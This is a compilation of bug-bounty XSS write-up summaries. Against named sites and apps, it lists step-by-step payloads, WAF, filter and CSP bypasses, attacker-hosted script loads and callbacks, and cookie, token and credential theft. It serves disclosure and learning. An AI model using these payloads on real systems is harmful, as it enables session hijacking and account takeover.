1. On a Shopify store using a third-party SaaS search product, test the search URL parameter q with "><img src=x onerror=confirm(document.domain)> - blocked.
2. Retry with the payload UNICODE-escaped: \u003cimg\u0020src\u003dx\u0020onerror\u003d\u0022confirm(document.domain)\u0022\u003e - the filter misses it and the browser renders the tags: https://redacted.com/redacted-search?q=<unicode payload> executes.
3. Enumerate other affected stores: Google dork inurl:/redacted-search?q= plus the vendor's published partner/customer list.
4. Manually verify each domain - 50+ brands/startups are affected; on some stores the WAF blocks the first request but the payload persists in the previous-search function and triggers afterwards.
5. Report to the SaaS app vendor (single root cause fixes all stores).

Root cause: The SaaS search endpoint's input filter does not decode unicode escapes before validation, while the output context renders the decoded tags - a decode-mismatch XSS replicated across every customer store.

> Source: https://prathapilango.medium.com/how-i-secured-50-brand-startups-in-shopify-stores-xss-responsible-disclosure-e38a72cf4a47

---

## onscrollend XSS - script-free event triggering via a scrollable custom tag and URL fragment

**Target:** subdomain with SSO RelayState form (deep directory fuzz finding)

**Severity/Bounty:** ->

1. Deep directory fuzzing on a Subfinder-found subdomain uncovers a hidden 200 directory that redirects to an SSO login via manual form submission.
2. Get a reflection on the form's page parameter: it lands inside <input type="hidden" name="RelayState" value="...?page=INJECTION">.
3. type="hidden" is defined BEFORE the injection point, so injected type overrides (type=image etc.) lose priority; <style> and <script> tags are strictly blocked, killing CSS-animation and script approaches.
4. Fuzz tag x event combinations with Intruder (cluster bomb: tag placeholder + event placeholder).
5. Build an onscrollend payload using a scrollable element made purely of HTML/style: <xss onscrollend=alert(1) style="display:block;overflow:auto;border:1px dashed;width:500px;height:100px;"> + ~36 <br> padding tags + <span id=x>test</span></xss>.
6. Append the URL fragment #x to the crafted link - the browser auto-scrolls to the anchor, finishing a scroll, and onscrollend fires with no JavaScript, user interaction, <script> or <style>.

Root cause: Unencoded reflection inside a hidden input, with event-handler-based XSS still reachable because onscrollend can be triggered purely by HTML layout and fragment navigation when script/style tags are filtered.

> Source: https://medium.com/@rAmpancist/art-of-onscrollend-demonstrating-xss-through-scroll-events-write-up-d3b33afaaf64

---

## Stored XSS under a 30-character limit - dangling-markup script tag with a short-host external script

**Target:** target with 'Shared by <name>' rendering

**Severity/Bounty:** ->

1. Inject into the first-Name field, which is stored and rendered in 'Shared by <name>' - basic payloads like <img/src=x onerror=alert()> trip the WAF (form silently refuses to submit).
2. Payloads that pass must also fit the 30-character backend limit on the first name.
3. Use an external-script shape: <script/src=URL> WITHOUT a closing tag (dangling markup) - the page's own next closing tag after the injection point completes the element, and everything between is treated as nonsense JS.
4. Shorten the script URL to <=17 chars: use XSSHunter's external script (https://js.rip/xxxxx) and reserve a shorter filename in its settings.
5. Final payload ~30 chars: <script/src=https://js.rip/<short> - executes on every page rendering the shared-by name (stored XSS).

Root cause: The first-name field is stored and rendered unencoded with only a WAF and a length cap as defenses; the dangling-markup script-tag shape defeats both because no closing tag or long payload body is needed.

> Source: https://kariiem.medium.com/how-i-found-my-first-stored-xss-waf-characters-limitation-bypass-cc414c4fadde

---

## CloudFront logic bypass by parameter-value enumeration - the unanticipated unit=7 value reflects and executes XSS

**Target:** training.weather.gov (US National Weather Agency, VDP)

**Severity/Bounty:** -> (accepted after 4 days)

1. Enumerate the legitimate values of a reflected parameter: /pds/climate/index.php?unit=1..7 - values 1-6 are filtered by the Amazon CloudFront ruleset in front of the app.
2. unit=7 is NOT covered by the CloudFront logic (an unanticipated value the ruleset was never written for) - the input is reflected to the screen.
3. Deliver the XSS through the uncovered value: ?unit=7'"><Svg Only=1 OnLoad=confirm(atob("..."))> - executes on the page.
4. Report via the responsible channel; accepted as valid.

Root cause: The CloudFront protection logic was built around the parameter's known values, so any legitimate-but-unanticipated value (unit=7) escapes the filter entirely and reaches the reflecting application unvalidated.

> Source: https://royzsec.medium.com/bypassed-the-amazon-cloudfront-logic-and-got-xss-at-the-national-weather-agency-of-the-u-s-100af330430a

---

## Stored XSS in the Apple discussions profile Location field ($5,000)

**Target:** discussions.apple.com (Apple Security)

**Severity/Bounty:** $5,000 (Hall of Fame, June 2022)

1. Register a profile on discussions.apple.com (the Apple user/dev community).
2. Edit the profile and place the payload in the Location (or Bio) field: "><svg/onload=alert(1)>
3. The payload stores and executes on profile view - a trivially exploitable stored XSS.
4. Report via product-security@apple.com; rewarded after a 3-month process + Hall of Fame listing.

Root cause: The user-profile Location/Bio fields are stored and rendered without HTML encoding on the discussions platform.

> Source: https://medium.com/@xrypt0/how-did-i-easily-find-stored-xss-at-apple-and-earn-5000-3aadbae054b2

---

## CSTI to DOM XSS in Vue.js - the $emit.constructor gadget after alert-is-not-a-function

**Target:** VDP on HackerOne (two subdomains of the same company)

**Severity/Bounty:** ->

1. While testing parameters, notice {7*7} reflects as 49 - template injection; SSTI attempts fail because the template engine is CLIENT-SIDE (Vue.js), so impact is limited to the browser - escalate to DOM XSS instead.
2. Try {{alert(document.cookie)}} - it does not fire, but the console throws 'Uncaught TypeError: alert is not a function' originating from a Vue.js line.
3. Inspect that line in the browser debugger: a new Function is constructed from the 'code' content - set a breakpoint to understand the flow.
4. Exploit the constructor property of a Vue instance member: {{$emit.constructor}} returns the Function constructor.
5. Craft a function from it and invoke: {{$emit.constructor alert(document.cookie) ()}} - alert fires: JavaScript execution / DOM XSS via client-side template injection.
6. The same bug existed on a second subdomain of the company - always re-test found patterns across sibling subdomains.

Root cause: User-controlled input is evaluated as a Vue.js client-side template expression, and Vue's exposed instance members ($emit) provide a constructor chain that reaches arbitrary JavaScript execution despite blocked direct calls.

> Source: https://medium.com/@amrkadry7/how-i-got-js-execution-dom-xss-via-csti-58a4171c2963

---

## CKEditor 4.3.3 CVE battery - the {cke_protected} comment-bypass payload on an outdated editor

**Target:** government educational (college) website

**Severity/Bounty:** -> (CVE battery: 2022-24728, 2021-33829, 2021-32809, 2021-32808, 2021-41164, 2021-41165, 2021-37695)

1. During enumeration, locate exposed CKEditor instances (web editor reachable without auth) and fingerprint the version - here CKEditor 4.3.3.
2. Match the version against the CKEditor advisory history: 4.3.3 predates the fixes for CVE-2022-24728 (comment-content XSS) plus the 2021 mXSS batch (CVE-2021-33829/32809/32808/41164/41165/37695).
3. Fire the comment-bypass payload through the editor: Xss <!-- {cke_protected} --!> <img src=x onerror=`alert(1)`> - -> Attack (the {cke_protected} marker smuggles the payload past CKEditor's content filter; the nested variant <!-- {cke{cke_protected}_protected} --!> works against the double-encoding fix).
4. Confirm the alert fires in the rendered page - stored/reflected XSS via the editor component.
5. Same recon pass also flagged SSH on port 22 running a version vulnerable to CVE-2023-48795 (Terrapin) - enumerate protocol versions on every open service, not just web.
6. Technique: fingerprint every visible component version and run the full applicable CVE set; old CKEditor builds are a reliable XSS source because the comment-protection bypass family has public payloads.

Root cause: An unauthenticated CKEditor 4.3.3 instance is exposed with no CSP hardening, and the editor's content-filter comment-protection mechanism is bypassable, enabling stored XSS via the {cke_protected} payload family.

> Source: https://medium.com/@p.ra.dee.p_0xx01/found-multiple-bugs-xss-mitm-sec-misconf-in-an-educational-site-5a3804085da0

---

## Self-XSS made practical - clickjacking plus auto-clipboard copy turns a dead reflection into two-interaction XSS

**Target:** TikTok (search bar reflection)

**Severity/Bounty:** -> (H1-triaged; resolved ineligible by the vendor)

1. Find the reflection: the search bar renders injected HTML client-side (server encodes characters, client-side rendering does not) - but there is no parameter the payload reflects into, so it is self-XSS.
2. Enumerate escalations: CSRF, web caching - dead ends; check clickjacking: the site is framable.
3. Build the attack page: iframe the vulnerable page (clickjacking) and auto-copy the XSS payload to the victim's clipboard with document.execCommand('copy') from a hidden textarea.
4. Prompt the victim with an alert: 'Please paste into search and press enter' - two interactions total (visit + paste/enter).
5. The pasted payload executes as XSS; a BXSS collector on the attacker server receives the cookies.
6. Outcome: H1 triaged it and TikTok initially agreed to pay, then resolved as ineligible - the chain itself stands as a technique.
7. Technique: a self-XSS with no parameter is not dead - pair it with clickjacking (if the page is framable) and clipboard auto-copy to reach a two-interaction exploit; keep payload prompts credible to the site's UX.

Root cause: The client-side rendering path decodes and executes pasted HTML that the server-side encoding was meant to neutralize, and the page's framability plus clipboard APIs let an attacker deliver the payload with minimal interaction.

> Source: https://19whoami19.medium.com/xss-on-tiktok-d2aa209c746d

---

## Laravel Ignition debug-page XSS - the reflection lives at /_ignition/scripts/

**Target:** multiple *.target.com scoped domains (Laravel framework)

**Severity/Bounty:** high (3+ domains affected)

1. During scoped-domain enumeration, detect Laravel via fingerprinting (Wappalyzer).
2. Run directory enumeration to discover debug/ignition endpoints.
3. Check the Ignition debug paths: /_ignition/... (the error-page debugger shipped with Laravel when APP_DEBUG is on).
4. Inject the payload into the scripts path: /_ignition/scripts/--><svg onload=alert('x')> - the debug page reflects the URI segment unescaped and the alert fires.
5. The same payload reproduced on 3+ scoped domains sharing the framework and misconfiguration.
6. Technique: every Laravel find gets an /_ignition/ probe - debug-mode Ignition pages reflect URI input; also check /_ignition/execute-solution for the older RCE-grade CVEs (CVE-2021-3129).

Root cause: Laravel Ignition's debug page reflects request URI segments into HTML without encoding while debug mode is enabled in production.

> Source: https://medium.com/@p.ra.dee.p_0xx01/found-bug-cross-site-scripting-xss-in-laravel-debug-mode-a91939284541

---

## Swagger-UI remote config XSS - host the .json/.yaml pair on GitHub raw links

**Target:** crypto exchange (redacted.com/swagger-ui/)

**Severity/Bounty:** -> (DOM XSS -> ATO)

1. Locate exposed Swagger-UI instances during scope scanning: https://redacted.com/swagger-ui/ (large scopes yield several).
2. Test the documented API endpoints unauthenticated - here the API itself was properly gated (no auth bypass).
3. Research the known Swagger-UI config injection class: an exposed Swagger-UI accepts a url/config parameter that points it at a REMOTE OpenAPI document, and the remote document is rendered into the DOM without sanitization.
4. Prepare two attacker-hosted files: scripty.json (a Swagger-UI configuration file - .json is an accepted extension) that references your second file, and scripty.yaml (the OpenAPI document containing the JavaScript XSS payload, e.g. in description/title fields).
5. Tip: no server needed - upload both files to a GitHub repository and use the raw.githubusercontent.com links.
6. Feed the target's Swagger-UI the remote config (url=https://raw.githubusercontent.com/you/repo/main/scripty.json) - the DOM XSS fires in the target's origin; a document.cookie payload steals the session (account takeover on the exchange).
7. Technique: every /swagger-ui/ find gets a remote-config probe even when the API is locked down - the UI renderer itself is the vulnerability; GitHub raw links remove all hosting friction for the PoC.

Root cause: The exposed Swagger-UI instance loads remote configuration/OpenAPI documents from an attacker-controlled URL and renders them unsanitized, executing injected JavaScript in the target origin.

> Source: https://scr1pty.medium.com/how-i-found-xss-in-swagger-ui-leading-to-account-takeover-on-bug-bounty-8d419c6b95d5

---

## Filename-reflection self-XSS to full reflected XSS - dot-free JS plus a multipart CSRF uploader

**Target:** target.com 'Contact Us' form (file upload)

**Severity/Bounty:** -> (self-XSS escalated to exploitable reflected XSS)

1. Locate the reflection: the contact form's file upload rejects unknown extensions - uploading helloworld.fakeext returns an error 'The file extension provided 'helloworld.fakeext' does not match the expected media types' with the filename REFLECTED.
2. Confirm HTML injection in the filename - works; but alert(document.domain) fails because the validator parses '.domain' as a file extension.
3. Use DOT-FREE JavaScript: alert(document['domain']) - bracket notation avoids every dot in the payload.
4. The upload is a POST with multipart/form-data, so the injection is self-XSS only - cross-site weaponization needs a CSRF PoC that includes the FILE part.
5. Burp's built-in CSRF PoC generators (including the multipart variant) handle the form fields but NOT the file upload - write custom JavaScript instead.
6. The PoC script: dynamically add hidden inputs to a form, convert base64-encoded payload data into a File object, attach it to the form data, and auto-submit the form - the victim's browser performs the multipart upload with the malicious filename.
7. The reflected XSS now fires on any logged-in visitor's browser without interaction beyond page load.
8. Technique: (1) file-extension validation error pages are reflection points - probe the FILENAME for XSS; (2) when dots break the payload (extension parsers), switch to bracket notation and dot-free JS (document['domain'], globalThis, String.fromCharCode); (3) self-XSS in a multipart upload becomes exploitable with a hand-rolled JS PoC that builds the File from base64 and auto-submits - Burp's PoC generator cannot do the file part.

Root cause: The upload validation error reflects the attacker-controlled filename unescaped, and the multipart POST can be driven cross-site, converting a self-XSS into an exploitable reflected XSS.

> Source: https://mchklt.medium.com/self-xss-via-filename-csrf-on-contact-us-multipart-data-form-f852dd539547

---

## javascript: scheme bypass via @-detection + CSS-callback token deletion race

**Target:** private program (Intigriti), dashboard-sharing application

**Severity/Bounty:** -> (XSS -> ATO)

1. Map the app: users create dashboards (with custom CSS) and per-dashboard access tokens with permissions and expiry; viewers open https://redacted.com/dashboard/12345?token=xxxx; on token expiry the client-side JS redirects: window.location = expiryUrl (the dashboard's configurable redirect target).
2. Recognize the sink: the expiry redirect is client-side and unsanitized - a javascript: URL in expiryUrl would execute on whoever views the dashboard when the token expires.
3. The server regex-blocks javascript: URLs - probe its logic: bare paths (/path123), relative paths (path123/path111) all pass; full URLs only pass with http:// or https:// - the server checks 'path or full URL' and rejects full URLs with a bad protocol.
4. Find the bypass: javascript:hello@hello.com is ACCEPTED - the server assumes the http:// protocol whenever it detects an @ character (userinfo only exists in http-style URLs).
5. The payload needs @ inside valid JS: javascript:code//hello@hello.com fails (a / before @ makes the server treat @ as part of the path); javascript:code%2f%2fhello@hello.com (URL-encode the slashes) passes validation and stays valid JS.
6. Solve the timing problem: the redirect fires only on token EXPIRY, and you cannot hand the victim a pre-expired token (the server rejects invalid tokens at page load).
7. The race: any token can be deleted via an API endpoint - DELETE /token/<TokenID>. The dashboard supports custom CSS: add @import url("https://attacker.com/csscallback") - when the victim loads the dashboard, the attacker's server receives the CSS callback.
8. On callback, immediately DELETE the token the victim is using - the token becomes invalid mid-session, the client-side expiry logic fires, and the victim is redirected to javascript:alert(document.cookie)%2f%2fhello@hello.com - XSS in the victim's session, cookies exfiltrated, account takeover.
9. Technique: (1) protocol-regex bypasses: an @ in the URL makes validators assume http:// - use it to smuggle javascript: schemes, with %2f%2f keeping the JS syntactically valid; (2) when an attack requires a server-side state change at victim-load time (token expiry, deletion, revocation), drive it with a CSS @import/external-resource callback from the rendered page - the callback IS your signal; (3) client-side redirects on token/session expiry are XSS sinks.

Root cause: The dashboard's client-side expiry redirect assigns window.location from a user-controlled expiryUrl, and the server's javascript: filter is bypassable with an @-containing URL, while the CSS import callback lets the attacker expire the victim's token on demand.

> Source: https://medium.com/@Nightbloodz/a-beautiful-bug-interesting-url-scheme-bypass-race-condition-61109771a250

---

## Support-chatbot widget XSS - the unauthenticated inbox behind a zip-code gate

**Target:** icecream.com (Bugcrowd BBP, identity withheld - report in triage)

**Severity/Bounty:** accepted (triggered) on Bugcrowd

1. While intercepting the main corporate site in Burp, a broken registration flow (page redirects with no account created) led to browsing for other functionality - an intriguing endpoint turned out to be a CHATBOT support program.
2. The chatbot agent asks for a five-digit zip code; entering any random code grants access to a support inbox - note the weak pre-auth gate.
3. Send a basic HTML payload in the chat: <h1>Hi</h1> - it is reflected back rendered (HTML injection confirmed).
4. Escalate to script execution with an event-handler payload that survives the chat's rendering: <button onclick="alert(document.cookie)">XSS</button>
5. The payload renders as a clickable button inside the chat response; clicking it fires alert(document.cookie) - session cookie accessible.
6. Check program scope first: CSRF was explicitly out of scope here, so the XSS-cookie-theft angle was the reportable one.
7. Report with PoC; the payload eventually triggered and the finding was accepted.
8. Technique: (1) chatbot/support widgets are easy-to-miss attack surface reachable when primary flows are broken - enumerate them via Burp history, not just the visible site; (2) trivial pre-auth gates (any zip code) mean the reflection is reachable unauthenticated; (3) event-handler buttons (onclick) are a reliable escalation when <script> is stripped but the HTML renders.

Root cause: The support chatbot reflected chat message content into the DOM without encoding, allowing HTML injection and JavaScript execution via an event-handler attribute, reachable behind only a trivial zip-code gate.

> Source: https://medium.com/@bhuiyanaman71/my-first-bug-on-a-bbp-fdd512307284

---

## Blind XSS in the post-chat FEEDBACK form - collector harvests admin creds from the dashboard

**Target:** redacted.com subdomain (public HackerOne program)

**Severity/Bounty:** $$$$ bounty (blind stored XSS -> full admin ATO)

1. Recon: subfinder + amass + assetfinder + subdomainfinder.c99.nl -> httpx for alive (-sc -o alive.txt) -> screenshot everything with aquatone/gowitness; an interesting subdomain stands out visually.
2. On the subdomain find a SUPPORT CHAT form; inject blind-XSS payloads everywhere in it (Name, Email, Question fields) and submit - the XSS does NOT fire from the main form.
3. END the chat session - a FEEDBACK form appears afterwards; inject the blind-XSS payload there and submit - the payload FIRES in the agent/admin context.
4. The collector report contains: admin cookies, page source, a screenshot of the administrator dashboard, and the dashboard URL.
5. Cookie transplant to redacted.com/chat fails (session binding), but the collector's captured page data contains the admin's Org ID, email, and PASSWORD typed/stored in a form on the dashboard.
6. Log in with the harvested credentials - full administrator access to the dashboard; report the chain (blind XSS -> credential capture -> admin ATO).
7. Technique: (1) the feedback/rating form AFTER a support chat is a separate, often-unsanitized blind-XSS surface - test it even when the chat form itself is clean; (2) blind-XSS value is not just cookies: the collector sees every value rendered on the admin page (org IDs, emails, credentials visible in forms/screenshots); (3) when cookie reuse fails, mine the captured DOM/page data for login credentials instead.

Root cause: The post-chat feedback form stored and rendered user input in the agent/admin dashboard without sanitization, and the dashboard page itself exposed the administrator's credentials to script running in its context.

> Source: https://medium.com/@shari7a0x/how-we-got-for-a-blind-stored-xss-to-ato-2e9b939055ec

---

## replace()-only-first-occurrence bypass - javascript:javascript: after reading the sourcemap

**Target:** web app with express frontend + webpack sourcemap + OAuth login

**Severity/Bounty:** High 7.4 (HackerOne CVSS with environmental metrics)

1. Read the front-end source: the app ships webpack with SOURCE MAPS enabled - the original source is readable in browser devtools; find the post-login redirect parameter in the query string (name: to).
2. Confirm open redirect: ?to=https://google.com redirects to google.com.
3. Try XSS directly with a javascript: URL in the redirect param - blocked (sanitized).
4. Back in the sourcemap source, find the sanitization: a replace() call stripping the scheme - but JavaScript's String.replace with a STRING argument replaces only the FIRST occurrence.
5. Bypass: double the prefix so the first replacement strips one copy and leaves a valid scheme - javascript:javascript:alert(1) (the same trick as PHP preg_replace single-pass bypasses learned in CTFs).
6. XSS executes; escalate to token theft - the bearer token is stored in localStorage: javascript:alert(localStorage.getItem("token"))
7. Report with CVSS:3.0/AV:N/AC:L/PR:L/UI:R/S:U/C:L/I:L/A:N/CR:H/IR:H/AR:H - High 7.4.
8. Technique: (1) enabled sourcemaps = read the real frontend source and understand the exact sanitizer before firing payloads; (2) any first-occurrence-only replace() (string-arg) is bypassed by doubling the target substring - works for scheme strips, prefix strips, one-token removals; (3) check where bearer tokens live (localStorage/sessionStorage/cookie) the moment XSS fires - localStorage tokens are one expression away.

Root cause: The redirect sanitizer used String.replace() with a string argument, removing only the first occurrence of the javascript: scheme, so a doubled prefix bypassed it and executed script in the OAuth-logged-in context.

> Source: https://medium.com/@rifqihz/bounty-weekend-ctf-level-xss-in-a-real-world-application-7a9278bc7018

---

## Share-link stored XSS - the filter_list text param renders on the visualization page

**Target:** datasearch.globe.gov / vis.globe.gov (NASA globe.gov, Bugcrowd VDP)

**Severity/Bounty:** P3-class (NASA Hall of Fame + token of appreciation)

1. Enumerate subdomains of the NASA scope (globe.gov listed on Bugcrowd) - e.g. subdomainfinder.c99.nl - to find datasearch.globe.gov.
2. On datasearch.globe.gov use the search UI: type any 'Site name' filter, select any protocol filter.
3. With Burp proxying, click the SHARE button at the top of the page.
4. In the captured request, modify the 'text' parameter of key '0' inside the filter_list parameter to: <img src=x onerror=alert(1)> (URL-encode as needed).
5. Forward the request and take the share link from the browser: https://vis.globe.gov/GLOBE/?vis_mode=adat&load_filter=<id>
6. Opening the share link triggers the XSS - the filter text is STORED server-side (load_filter ID) and re-rendered on the visualization page: stored XSS via the share feature.
7. Report to the NASA VDP; P5-graded reports do not reach HoF, this one was P3-class - triaged same day, Hall of Fame listing followed.
8. Technique: (1) any 'share/save view' feature that serializes user filters into a stored, link-loadable object is a stored-XSS candidate - the payload persists server-side and fires for EVERY visitor of the link; (2) nested JSON parameters (filter_list[0].text) are frequently missed by template escaping; (3) on VDPs like NASA's, severity floors decide HoF listing - a stored XSS clears it where informational reports do not.

Root cause: The share feature stored user-supplied filter text server-side and rendered it unescaped on the public visualization page loaded via the share link, allowing stored XSS.

> Source: https://infosecwriteups.com/how-i-hacked-nasa-0715b6b5d7b8

---

## Zero-padded HTML entity inside onload - rebuilding blocked characters

**Target:** support-uat.microsoft.com (MSRC)

**Severity/Bounty:** reflected XSS filter bypass (MSRC)

1. Probe the search field with ibrahim"> - the response shows &#x27;ibrahim&quot;&gt;&#x27; - input is HTML-entity encoded (quotes and brackets escaped).
2. After 100+ manual payloads fail, the working bypass: <svg onload=alert&#0000000040"1")>
3. The trick: the ( character is written as an HTML entity with LEADING ZEROES (&#0000000040; = &#40; = '(') - the filter misses it, but the browser decodes entities inside the event-handler attribute value, reconstructing alert("1").
4. Final URL form: /search/results?query=%3Csvg+onload%3Dalert%26%230000000040%221%22)%3E&isEnrichedQuery=false
5. Technique: (1) when a filter entity-encodes quotes/brackets but the injection lands INSIDE an attribute (onload=...), entity-encode the characters the filter blocks and let the browser decode them in context; (2) zero-padding the entity (&#0000000040; vs &#40;) evades naive regexes that match canonical entity forms; (3) mass payload libraries (encoded variants) pay off exactly here - 1-in-2500 payloads was the winner on this filter.

Root cause: The input filter HTML-entity-encoded canonical special characters but did not account for zero-padded entity encodings decoded by the browser inside event-handler attributes, allowing reconstruction of executable JavaScript.

> Source: https://ibrahimxss.medium.com/discovering-a-reflected-xss-filter-bypass-my-journey-into-microsofts-support-uat-subdomain-f9be22d8d795

---

## OSS-repo hunting - the iframe tag that survived SuiteCRM's case-update filter (CVE-2024-36417)

**Target:** SuiteCRM (open source, self-hosted lab -> CVE-2024-36417)

**Severity/Bounty:** CVE-2024-36417 (published 2024-06-10)

1. Pick the target lane: search GitHub for well-maintained open-source CRM/repository projects (decent stars, frequent commits) - SuiteCRM qualifies; clone and run the server locally.
2. Map the app by clicking every button, hyperlink and navigation for about an hour.
3. Find the multi-user feature: 'Case updates' - user1 posts an update on a case, user2 views it (a stored-reflection surface).
4. Classic XSS payloads are filtered; most tags fail - but the <iframe> tag survives.
5. Post <iframe src="https://test.attacker.com"> as a case update from user1; log out, log in as user2, view the case - the iframe renders.
6. Prove script execution: serve an attacker page (express server returning <script>alert('You are hacked')</script>) port-forwarded via ngrok; post <iframe src="https://<ngrok-host>"> as the case update; user2's view executes the script.
7. Report to the maintainer (GHSA advisory); CVE assigned - CVE-2024-36417.
8. Technique: (1) open-source repo hunting converts bug-bounty skills into CVEs - maintained projects with security advisories respond and assign CVEs; (2) when tag filters block script/img/svg, iframes are frequently forgotten - an iframe pointing at an attacker page is full XSS equivalence (defacement, cookie stealing, ATO chaining); (3) build the PoC with ngrok + a one-line express server; (4) multi-user 'update/comment' features are the default stored-XSS surface in CRUD-heavy apps like CRMs.

Root cause: The Case Updates feature stored and rendered user input with a tag filter that allowed iframe elements, enabling persistent cross-site scripting through iframes pointing to attacker-controlled content.

> Source: https://1-day.medium.com/how-i-discovered-my-first-cve-3692fab374ab

---

## javascript: URL in the Lists link field - stored XSS needing a CTRL+C trigger

**Target:** lists.microsoft.com (MSRC)

**Severity/Bounty:** stored XSS (MSRC)

1. Log in at https://lists.microsoft.com/ and create a new list; add a new item.
2. Click 'Add Column' - provide a title and description.
3. Click the blank field box of the created column - a popup asks for a LINK and display text.
4. In the link field enter: javascript:alert(document.cookie) - in the display text field enter any text; save.
5. Trigger: press CTRL+C and click on the displayed text - the XSS popup fires (the keyboard step is sometimes required depending on browser - test both ways).
6. Impact: stored XSS in a shared list - session hijacking, content manipulation for other list users.
7. Technique: (1) any UI field that stores a URL (link columns, 'website' profile fields, hyperlink dialogs) must be tested with javascript: scheme input - scheme validation is frequently missed in rich-text/link widgets; (2) if the payload does not fire on plain click, try keyboard-assisted interactions (CTRL+C, copy, focus events) - the render path can differ; (3) Microsoft Lists column types are a recurring surface - link-type columns store what you give them.

Root cause: The list column's link field accepted and stored javascript: scheme URLs without scheme validation, executing script when another user interacted with the stored link.

> Source: https://ibrahimxss.medium.com/discovering-a-critical-security-vulnerability-my-journey-into-microsofts-lists-subdomain-f3e95ce68929

---

## Filename payload on Khoros /t5/ forums - stored XSS via upload attachment name

**Target:** powerusers.microsoft.com (MSRC; same finding on techcommunity.microsoft.com - identical Khoros /t5/ platform)

**Severity/Bounty:** stored XSS + HTML injection (MSRC)

1. Log in at https://powerusers.microsoft.com and open a forum post page: /t5/forums/postpage/choose-node/true/board-id/<board>
2. Click 'Drag and drop here or browse files to attach'.
3. Prepare a file whose NAME contains the payload: "><img src=x onerror=prompt(document.domain);>.pdf
4. Upload it - the attachment filename is stored and rendered unescaped on the page: stored XSS + HTML injection when the file entry is displayed.
5. Note: ALL file extensions work, not just .pdf - the vulnerability is in the filename rendering, not the file handling.
6. Impact: session token theft, phishing page injection, content manipulation for every viewer of the thread.
7. The identical payload and flow reproduce on techcommunity.microsoft.com (same Khoros /t5/ forum platform) - platform-wide class, report per-subdomain.
8. Technique: (1) forum attachment uploads render FILENAMES in thread listings - always put a payload in the filename before concluding an upload feature is clean; (2) the "> prefix breaks out of the anchor/attribute context the filename is rendered into; (3) Khoros-style community forums (/t5/ URL signature) across an enterprise's subdomains share the same flaw - sweep every forum subdomain once one works.

Root cause: The forum software rendered attachment filenames in thread pages without HTML encoding, allowing stored cross-site scripting and HTML injection through file-upload names on any file extension.

> Source: https://ibrahimxss.medium.com/discovering-critical-security-vulnerabilities-my-journey-into-microsofts-power-apps-portal-86e28311448e

---

## xbox.com search - the //j\javascript: prefixed-URI bypass ($2,000)

**Target:** www.xbox.com/en-us/search (MSRC)

**Severity/Bounty:** $2,000 (MSRC)

1. Navigate to https://www.xbox.com/en-us/search?q= - the main-domain search field.
2. Test the q parameter systematically with a large encoded-payload set (the author's automated run covered ~2500 variants).
3. The working payload: //j\javascript:alert(document.domain)
4. Final URL: https://www.xbox.com/en-us/search?q=%2F%2Fj%5C%5Cjavascript%3Aalert%28document.domain%29
5. The payload executes - reflected XSS on the main Xbox domain; bounty $2,000.
6. Technique: (1) the //j\ prefix (scheme-relative-looking junk + backslash) evades filters that block or strip a leading javascript: scheme while the browser still normalizes and executes the javascript: URI - add prefixed variants to any payload list; (2) high-traffic search parameters on main domains still pay thousands - do not skip them because they look picked-over; (3) this is the second kept payload from this author found only by brute encoded-variant coverage (see the zero-padded entity bypass) - encoded-form libraries, not just canonical payloads, are what beat these filters.

Root cause: The search parameter was reflected into the page without adequate sanitization, and the filter did not account for prefixed javascript: URI forms that browsers normalize and execute.

> Source: https://ibrahimxss.medium.com/discovering-a-reflected-xss-vulnerability-my-journey-into-microsofts-xbox-com-d607751be100

---

## Release-plans Add Note - stored XSS and HTML injection behind the note description

**Target:** releaseplans.microsoft.com (MSRC)

**Severity/Bounty:** stored XSS + HTML injection (MSRC)

1. Log in at https://releaseplans.microsoft.com and open a feature view, e.g. /en-US/?app=Power+Apps.
2. Add some features for release plans, then go to 'My release plans'.
3. Open a plan and select 'Add Note'.
4. Intercept the note request in Burp and change the note description to XSS / HTML injection payloads; send.
5. Reload the plan - the injected code executes: stored XSS and HTML injection in the note description.
6. Additional lead noted by the author: the community release-notes system is keyed by a 'release notes hash ID' - brute-forcing that hash may allow injecting payloads into COMMUNITY release notes (wider blast radius); the note-field flaw is the proven half.
7. Technique: (1) every 'note'/'comment'/'description' field on collaborative planning features is a stored-XSS surface - intercept the write request rather than trusting the rich-text editor; (2) MSRC-grade: the same feature class repeats across Microsoft's planning/documentation subdomains - sweep siblings once one works.

Root cause: The release-plans note description was stored and rendered without sanitization, allowing persistent cross-site scripting and HTML injection for other users viewing the plan.

> Source: https://ibrahimxss.medium.com/discovering-critical-security-vulnerabilities-my-journey-into-microsofts-release-plans-subdomain-c47621b2da2d

---

## CSP in a meta tag AFTER the injection point - comment it out with <!--- and load external JS

**Target:** customer-service platform, private program (redacted as ABC Communications)

**Severity/Bounty:** high (initially downgraded to medium, restored) - maximum high bounty

1. Find the deviation: the knowledge-base feature looked and behaved differently from the rest of the application - when devs deviate from their own patterns, bugs breed there. (The author used Caido with the bebiksior Caido Reflector workflow, which auto-flags any query value reflected in a response.)
2. The Reflector flags the locale parameter on a knowledge-base page as reflected; verify breakout with a simple payload - the classic script-tag payload trips CSP errors, but "><svg onload=alert()> fires.
3. Study the CSP delivery: this app does NOT send CSP in response headers - it loads the policy via a <meta> tag that appears AFTER the injection point in the HTML.
4. The bypass: append an HTML comment opener to the payload so everything after the injection - including the CSP meta tag - is commented out: "><script src='https://<your-host>/poc.js'></script><!---
5. With external script loading, build the impact PoC: the script reads the x-csrf-token from cookies (bypassing CSRF protections) and issues the API call that ADDS the attacker account as an ADMIN of the victim tenant - tested ~15 times, worked every time: control over any tenant on the platform.
6. Severity-dispute round: the program downgraded to medium claiming same-organization exploitability only. The endpoint shape was /blah/<company-id>/blah/<unique-id>/blah/<unique-id> - so the exploit needed those three values for an arbitrary company.
7. Find the values: the FRONT-FACING (public, unauthenticated) knowledge-base page leaks the company id and both unique ids inside a script tag at the bottom of the page - enough to craft the exploit for ANY company. PoC against the program test account; reply: 'Noted. Adjusting back to high' - maximum high bounty awarded.
8. Technique: (1) check WHERE the CSP lives - a meta-tag CSP positioned after your injection point is commentable with <!--- (and its directives never apply to your payload); (2) reflection-detection workflows (Caido Reflector) surface locale/lang/query params you would never hand-test - run one over the whole proxy history; (3) features that deviate from the app's normal architecture (different widget, different pipeline) are disproportionately buggy; (4) when a program claims same-org-only, hunt the PUBLIC endpoint that leaks the internal identifiers your exploit needs - that is the difference between medium and high; (5) show max impact: a CSRF-token-stealing, admin-adding PoC script beats a bare alert().

Root cause: The application delivered its Content-Security-Policy via a meta tag rendered after the unsanitized reflection point, allowing the injected payload to comment out the entire policy, and a public knowledge-base endpoint leaked the company and object identifiers needed to target any tenant.

> Source: https://medium.com/@un1tycyb3r/the-one-where-i-owned-a-customer-service-platform-2fd4cff11b28

---

